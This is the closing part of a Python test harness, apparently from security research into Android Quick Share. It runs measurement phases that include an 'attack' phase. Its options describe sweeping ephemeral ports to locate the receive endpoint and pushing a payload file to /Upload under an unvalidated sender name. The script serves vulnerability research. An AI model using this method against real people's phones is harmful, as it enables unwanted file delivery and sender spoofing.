        t = [r["life"] for r in res if r["arm"] in ("tcp", "tls")]
        if q and t:
            say("  quiet %.1fs against touched %.1fs, difference %+.1fs"
                % (st.mean(q), st.mean(t), st.mean(q) - st.mean(t)))


def summary(cfg):
    """Print the one-screen comparison and write the final results.json.

    Every line here is a figure that has to be compared against the first
    handset's run, which is why the summary is deliberately short.

    Args:
        cfg: the parsed command line, unused here.

    Returns:
        None.
    """
    say("\n" + "=" * 74)
    say("SUMMARY")
    say("=" * 74)
    e = R["phases"].get("0_environment", {})
    say("  handset      %s %s, Android %s, %s"
        % (e.get("manufacturer", "?"), e.get("model", "?"),
           e.get("android", "?"), e.get("fingerprint", "?")))
    say("  Mosey        versionName %s, versionCode %s"
        % (e.get("mosey_versionName", "?"), e.get("mosey_versionCode", "?")))
    say("  port range   %s" % e.get("port_range", "?"))
    t2 = R["phases"].get("2_trigger", {})
    if t2.get("T1", {}).get("port"):
        say("  trigger      this Mac opened the endpoint in %.2f s"
            % t2["T1"]["seconds"])
    a = R["phases"].get("3_attack", {})
    if a:
        say("  attack       scan found port %s in %.1f s, matches the log: %s, "
            "delivered: %s" % (a.get("port_from_scan"), a.get("scan_seconds", 0),
                               a.get("scan_matches_log"), a.get("delivered")))
    f = R["phases"].get("4_families", {})
    if f:
        say("  families     %s" % (", ".join(sorted(f.get("first_answer", {})))
                                   or "nothing"))
    ports = sorted(set(R["ports_seen"]))
    if ports:
        inside = sum(1 for p in ports if 32700 <= p <= 47000)
        say("  ports        n=%d, all distinct: %s, min %d max %d, %d of %d "
            "inside 32700-47000"
            % (len(R["ports_seen"]), len(ports) == len(R["ports_seen"]),
               min(ports), max(ports), inside, len(ports)))
    w = R["phases"].get("6_window", [])
    for r in w:
        say("  window       %-6s %6.1fs%s"
            % (r["arm"], r["life"], "  (lower bound)" if r["capped"] else ""))
    json.dump(R, open(os.path.join(OUT, "results.json"), "w"), indent=1)
    say("\n  everything is in %s" % OUT)
    say("  keep that whole folder with the run record.")


def main():
    """Parse the command line, run the selected phases and print the summary.

    A phase that raises is reported and stepped over rather than ending the
    run, because a suite that loses six measurements to one failure is worth
    less than one that reports the failure and carries on.

    Returns:
        None.
    """
    global OUT, LOG
    ap = argparse.ArgumentParser()
    ap.add_argument("--only", type=int, action="append", default=[],
                    help="run only these phases, by number, repeatable: "
                         "--only 3 --only 4. Empty by default, meaning all "
                         "seven. Phase 0 always runs, since every later phase "
                         "needs the interface it returns.")
    ap.add_argument("--skip", type=int, action="append", default=[],
                    help="skip these phases, by number, repeatable. Empty by "
                         "default. --skip 6 is the usual one: the window arms "
                         "take about twelve minutes and answer a question about "
                         "the instrument rather than about the handset.")
    ap.add_argument("--file", default=os.path.join(HERE, "payload.jpg"),
                    help="payload delivered in phase 3. Default payload.jpg "
                         "beside this file. Its existence is NOT checked before "
                         "the run starts, so confirm it is there first or "
                         "phase 3 will fail after the whole preamble.")
    ap.add_argument("--name", default="NOT-A-REAL-DEVICE-1",
                    help="sender name shown on the consent prompt in phase 3. "
                         "Default NOT-A-REAL-DEVICE-1, the name in every "
                         "photograph in the paper. Change it only to show the "
                         "field is unvalidated, never to impersonate anything "
                         "real.")
    ap.add_argument("--lo", type=int, default=32768,
                    help="first port swept in phase 3. Default 32768, the "
                         "bottom of the kernel's configured ephemeral range, so "
                         "that no session can fall below the sweep. chain.py "
                         "starts at 32700 instead, trading coverage for speed.")
    ap.add_argument("--hi", type=int, default=60999,
                    help="last port swept in phase 3. Default 60999, the top of "
                         "that same configured range. Narrowing it to 47000 "
                         "makes the sweep much faster but would miss a session "
                         "above the highest port yet observed, which is exactly "
                         "the thing this phase is measuring.")
    ap.add_argument("--batch", type=int, default=4000,
                    help="ports dialled simultaneously per batch in phase 3. "
                         "Default 4000, capped at runtime by the file "
                         "descriptor limit. Lower it if the sweep is losing "
                         "sockets, raise it to shorten the sweep.")
    ap.add_argument("--wait", type=float, default=180.0,
                    help="seconds phase 3 keeps retrying /Upload while somebody "
                         "decides. Default 180, generous because the operator "
                         "may be reading the prompt rather than expecting it. "
                         "Lower it only when standing over the handset.")
    ap.add_argument("--max-life", type=float, default=200.0,
                    help="cap on each phase 6 arm, in seconds. Default 200. An "
                         "arm that reaches it is reported as a lower bound "
                         "rather than a measurement, so raise it, to 1800 or "
                         "more, when the question is the endpoint's true "
                         "ceiling rather than a comparison between arms.")
    cfg = ap.parse_args()

    stamp = time.strftime("%Y%m%d-%H%M%S")
    OUT = os.path.join(HERE, "handset2_%s" % stamp)
    os.makedirs(OUT, exist_ok=True)
    LOG = open(os.path.join(OUT, "run.log"), "w")
    R["started"] = stamp
    R["config"] = vars(cfg)

    say("#" * 74)
    say("# ONE HANDSET, EVERY MEASUREMENT.   %s" % stamp)
    say("#" * 74)
    say("Before you press Enter:")
    say("  the phone on the cable and unlocked")
    say("  the phone and this Mac on the SAME Wi-Fi")
    say("  Quick Share open, Receive tapped, and left on that screen")
    say("  no other Apple device nearby with an AirDrop sheet open")
    say("  the Mac's Ethernet unplugged")
    input("\nPress Enter to start. ")

    iface = p0_environment(cfg)
    # The fourth field of each tuple is the phase's rough cost in minutes, used
    # only to print a budget before the run so the operator knows how long to
    # stay.
    phases = [(1, p1_idle, "what the phone looks like idle", 1),
              (2, p2_trigger, "the trigger, and the port it opens", 3),
              (3, p3_attack, "the attack, and the /Upload diagnostic", 6),
              (4, p4_families, "which addresses the endpoint answers on", 4),
              (5, p5_session, "one session, sampled every eight seconds", 3),
              (6, p6_window, "three arms, does probing shorten the window", 12)]
    wanted = [x for x in phases
              if (not cfg.only or x[0] in cfg.only) and x[0] not in cfg.skip]
    budget = sum(x[3] for x in wanted)
    say("")
    say("RUNNING %d PHASES, roughly %d minutes in total" % (len(wanted), budget))
    for n, _, what, mins in wanted:
        say("   phase %d  ~%2d min   %s" % (n, mins, what))
    spent = 0
    try:
        for i, (n, fn, what, mins) in enumerate(wanted):
            say("")
            say("-" * 74)
            say(">>> PHASE %d of %d, %s.  about %d min, %d of ~%d min done"
                % (n, len(wanted), what, mins, spent, budget))
            say("-" * 74)
            t_phase = time.time()
            try:
                fn(cfg, iface)
            except Exception as ex:
                say("\n  PHASE %d FAILED: %s: %s" % (n, type(ex).__name__, ex))
            took = time.time() - t_phase
            spent += mins
            say("<<< phase %d done in %s. %d of %d phases finished, %s on the clock"
                % (n, _mmss(took), i + 1, len(wanted), elapsed()))
            json.dump(R, open(os.path.join(OUT, "results.json"), "w"), indent=1)
    except KeyboardInterrupt:
        say("\nstopped by hand after %s." % elapsed())
    summary(cfg)
    say("total wall clock %s" % elapsed())


if __name__ == "__main__":
    main()
